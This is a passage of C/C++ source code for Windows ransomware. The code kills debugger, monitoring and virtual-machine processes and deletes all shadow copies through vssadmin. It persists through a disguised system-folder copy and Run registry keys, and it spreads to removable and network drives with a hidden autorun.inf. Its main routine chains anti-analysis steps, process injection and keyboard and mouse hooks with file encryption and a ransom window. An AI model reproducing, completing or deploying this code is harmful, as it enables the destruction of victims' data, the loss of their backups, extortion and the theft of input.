        pe32.dwSize = sizeof(PROCESSENTRY32);
        
        if (Process32First(hSnapshot, &pe32)) {
            do {
                WCHAR* edr_processes[] = {
                    L"procexp.exe", L"procmon.exe", L"wireshark.exe", 
                    L"fiddler.exe", L"httpdebugger.exe", L"processhacker.exe",
                    L"vboxservice.exe", L"vboxtray.exe", L"vmtoolsd.exe",
                    L"vmwareuser.exe", L"vmwaretray.exe", L"x64dbg.exe",
                    L"ollydbg.exe", L"windbg.exe", L"ida.exe", L"ida64.exe",
                    NULL
                };
                
                for (int i = 0; edr_processes[i] != NULL; i++) {
                    if (_wcsicmp(pe32.szExeFile, edr_processes[i]) == 0) {
                        HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
                        if (hProcess) {
                            TerminateProcess(hProcess, 0);
                            CloseHandle(hProcess);
                        }
                    }
                }
            } while (Process32Next(hSnapshot, &pe32));
        }
        
        CloseHandle(hSnapshot);
    }
}

void elevate_privileges() {
    HANDLE hToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        LUID luid;
        if (LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &luid)) {
            TOKEN_PRIVILEGES tp;
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
        }
        CloseHandle(hToken);
    }
}

void delete_shadow_copies() {
    elevate_privileges();
    system("cmd.exe /c vssadmin delete shadows /all /quiet");
}

void propagate() {
    WCHAR current_path[MAX_PATH];
    GetModuleFileNameW(NULL, current_path, MAX_PATH);
    
    WCHAR system_path[MAX_PATH];
    GetSystemDirectoryW(system_path, MAX_PATH);
    wcscat_s(system_path, MAX_PATH, L"\\");
    wcscat_s(system_path, MAX_PATH, L"windows_security_service.exe");
    
    CopyFileW(current_path, system_path, FALSE);
    
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExW(hKey, L"Windows Security Service", 0, REG_SZ, (BYTE*)system_path, (wcslen(system_path) + 1) * sizeof(WCHAR));
        RegCloseKey(hKey);
    }
    
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExW(hKey, L"Windows Security Service", 0, REG_SZ, (BYTE*)system_path, (wcslen(system_path) + 1) * sizeof(WCHAR));
        RegCloseKey(hKey);
    }
    
    WCHAR drives[] = L"C:\\";
    DWORD drive_mask = GetLogicalDrives();
    
    for (int i = 0; i < 26; i++) {
        if (drive_mask & (1 << i)) {
            drives[0] = 'A' + i;
            UINT drive_type = GetDriveTypeW(drives);
            
            if (drive_type == DRIVE_REMOVABLE || drive_type == DRIVE_REMOTE) {
                WCHAR copy_path[MAX_PATH];
                wcscpy_s(copy_path, MAX_PATH, drives);
                wcscat_s(copy_path, MAX_PATH, L"\\");
                wcscat_s(copy_path, MAX_PATH, L"important_documents.exe");
                
                CopyFileW(current_path, copy_path, FALSE);
                
                WCHAR autorun_path[MAX_PATH];
                wcscpy_s(autorun_path, MAX_PATH, drives);
                wcscat_s(autorun_path, MAX_PATH, L"\\autorun.inf");
                
                FILE* autorun = _wfopen(autorun_path, L"w");
                if (autorun) {
                    fwprintf(autorun, L"[autorun]\nopen=important_documents.exe\naction=Open important documents\n");
                    fclose(autorun);
                    
                    SetFileAttributesW(autorun_path, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
                }
            }
        }
    }
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    HANDLE hMutex = CreateMutexW(NULL, TRUE, MUTEX_NAME);
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        return 0;
    }

    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);
    
    anti_debug();
    anti_vm();
    anti_edr();
    delete_shadow_copies();
    block_task_manager();
    dll_hijack();
    inject_into_processes();
    propagate();
    
    hKeyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(NULL), 0);
    hMouseHook = SetWindowsHookEx(WH_MOUSE_LL, MouseProc, GetModuleHandle(NULL), 0);
    
    ENC_CTX ctx;
    RAND_bytes(ctx.chacha_key, sizeof(ctx.chacha_key));
    RAND_bytes(ctx.chacha_nonce, sizeof(ctx.chacha_nonce));
    RAND_bytes(ctx.aes_key, sizeof(ctx.aes_key));
    RAND_bytes(ctx.aes_iv, sizeof(ctx.aes_iv));
    
    InitializeCriticalSection(&list_lock);
    InitializeCriticalSection(&stolen_data_lock);
    
    hEncryptionThread = CreateThread(NULL, 0, encryption_thread, &ctx, 0, NULL);
    if (!hEncryptionThread) {
        DeleteCriticalSection(&list_lock);
        DeleteCriticalSection(&stolen_data_lock);
        Gdiplus::GdiplusShutdown(gdiplusToken);
        ReleaseMutex(hMutex);
        CloseHandle(hMutex);
        return 1;
    }
    
    create_ransom_note(&ctx);
    create_ransom_window();
    
    if (hEncryptionThread) {
        WaitForSingleObject(hEncryptionThread, INFINITE);
        CloseHandle(hEncryptionThread);
    }
    
    if (hKeyboardHook) UnhookWindowsHookEx(hKeyboardHook);
    if (hMouseHook) UnhookWindowsHookEx(hMouseHook);
    
    DeleteCriticalSection(&list_lock);
    DeleteCriticalSection(&stolen_data_lock);
    Gdiplus::GdiplusShutdown(gdiplusToken);
    ReleaseMutex(hMutex);
    CloseHandle(hMutex);
    
    return 0;
}
